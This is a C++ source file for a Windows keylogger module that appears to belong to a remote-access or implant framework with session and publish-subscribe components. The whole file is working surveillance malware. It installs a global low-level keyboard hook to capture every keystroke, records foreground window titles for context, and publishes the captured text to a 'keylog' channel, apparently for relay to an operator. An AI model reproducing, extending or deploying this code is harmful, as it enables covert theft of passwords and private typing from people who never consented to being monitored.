#include "modules/keylogger.hpp"
#include "core/session.hpp"
#include "core/pubsub_broker.hpp"

KeyLogger* KeyLogger::m_instance = nullptr;

KeyLogger::KeyLogger(std::weak_ptr<Session> session) : 
    m_session(session), m_running(true), m_hook(nullptr) { m_instance = this; }
KeyLogger::~KeyLogger() { 
    m_instance = nullptr; 
    stop("", {});
}

void KeyLogger::start(const std::string& sub_action, const std::vector<std::string>& args) {
    m_running  = true;
    m_hook = SetWindowsHookEx(WH_KEYBOARD_LL, keyboard_proc, NULL, 0);
    m_winHook = SetWinEventHook(
        EVENT_SYSTEM_FOREGROUND,
        EVENT_SYSTEM_FOREGROUND,
        NULL,
        winevent_proc,
        0, 0,
        WINEVENT_OUTOFCONTEXT | WINEVENT_SKIPOWNPROCESS
    );

    MSG msg;
    while (m_running) {
        while (GetMessage(&msg, NULL, 0, 0)) {
            TranslateMessage(&msg);
            DispatchMessage(&msg);
        }
    }
    UnhookWindowsHookEx(m_hook);
    m_hook = nullptr;
    UnhookWinEvent(m_winHook);
    m_winHook = nullptr;
}
void KeyLogger::stop(const std::string& sub_action, const std::vector<std::string>& args) {
    m_running = false;
    PostQuitMessage(0);
}
void KeyLogger::run(const std::string& sub_action, const std::vector<std::string>& args) {}

// -------------------------------- PRIVATE METHODS --------------------------------

void KeyLogger::log_keystroke(int key) {
    std::string tmp;
    if (key == VK_BACK) 														    tmp = "[BACKSPACE]";
        else if (key == VK_RETURN) 													tmp = "[ENTER]";
        else if (key == VK_SPACE) 													tmp = "[SPACE]";
        else if (key == VK_TAB)														tmp = "[TAB]";
        else if (key == VK_SHIFT || key == VK_LSHIFT || key == VK_RSHIFT) 			tmp = "[SHIFT]";
        else if (key == VK_CONTROL || key == VK_LCONTROL || key == VK_RCONTROL)		tmp = "[CTRL]";
        else if (key == VK_MENU || key == VK_LMENU || key == VK_RMENU)				tmp = "[ALT]";
        else if (key == VK_ESCAPE) 													tmp = "[ESC]";
        else if (key == VK_OEM_PERIOD)												tmp = ".";
        else if (key == VK_OEM_COMMA)												tmp = ",";
        else if (key == VK_OEM_1)													tmp = ";";
        else if (key == VK_OEM_2)													tmp = "/";
        else if (key == VK_OEM_3)													tmp = "`";
        else if (key == VK_OEM_4)													tmp = "[";
        else if (key == VK_OEM_5)													tmp = "\\";
        else if (key == VK_OEM_6)													tmp = "]";
        else if (key == VK_OEM_7)													tmp = "'";
        else if (key == VK_OEM_MINUS)												tmp = "-";
        else if (key == VK_OEM_PLUS)												tmp = "=";
        else if (key == VK_CAPITAL)													tmp = "[CAPSLOCK]";
        else if (key == VK_DELETE)													tmp = "[DELETE]";
        else if (key == VK_HOME)													tmp = "[HOME]";
        else if (key == VK_END)														tmp = "[END]";
        else if (key == VK_PRIOR)													tmp = "[PAGEUP]";
        else if (key == VK_NEXT)													tmp = "[PAGEDOWN]";
        else if (key == VK_LEFT)													tmp = "[LEFT]";
        else if (key == VK_RIGHT)													tmp = "[RIGHT]";
        else if (key == VK_UP)														tmp = "[UP]";
        else if (key == VK_DOWN)													tmp = "[DOWN]";
        else if (key >= VK_F1 && key <= VK_F12)										tmp = "[F" + std::to_string(key - VK_F1 + 1) + "]";
        else if (key >= VK_NUMPAD0 && key <= VK_NUMPAD9)						    tmp = std::to_string(key - VK_NUMPAD0);
        else if (key >= 'A' && key <= 'Z') 											tmp = char(key);
        else if (key >= '0' && key <= '9') 											tmp = char(key);
        else																		tmp = "[" + std::to_string(key) + "]";
    
    PubSubBroker::get_instance().publish("keylog", (const uint8_t*)tmp.c_str(), tmp.size(), true);
}
LRESULT CALLBACK KeyLogger::keyboard_proc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (m_instance && nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* pKeyboard = (KBDLLHOOKSTRUCT*)lParam;
        int key = pKeyboard->vkCode;
        m_instance->log_keystroke(key);
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}
void CALLBACK KeyLogger::winevent_proc(HWINEVENTHOOK hook, DWORD event, HWND hwnd, LONG idObject, LONG idChild, DWORD dwEventThread, DWORD dwmsEventTime) {
    if (idObject != OBJID_WINDOW || !hwnd)
        return;

    // Get title
    wchar_t title[256];
    GetWindowTextW(hwnd, title, sizeof(title) / sizeof(wchar_t));
    if (title[0] == L'\0') return;
    int size = WideCharToMultiByte(CP_UTF8, 0, title, -1, NULL, 0, NULL, NULL);
    
    std::string res(size - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, title, -1, res.data(), size, NULL, NULL);
    
    std::string payload = "\n[ " + res + " ]\n";
    if (res == "Task Switching") return; // Ignore Alt+Tab window
    PubSubBroker::get_instance().publish("keylog", (const uint8_t*)payload.c_str(), payload.size(), true);
}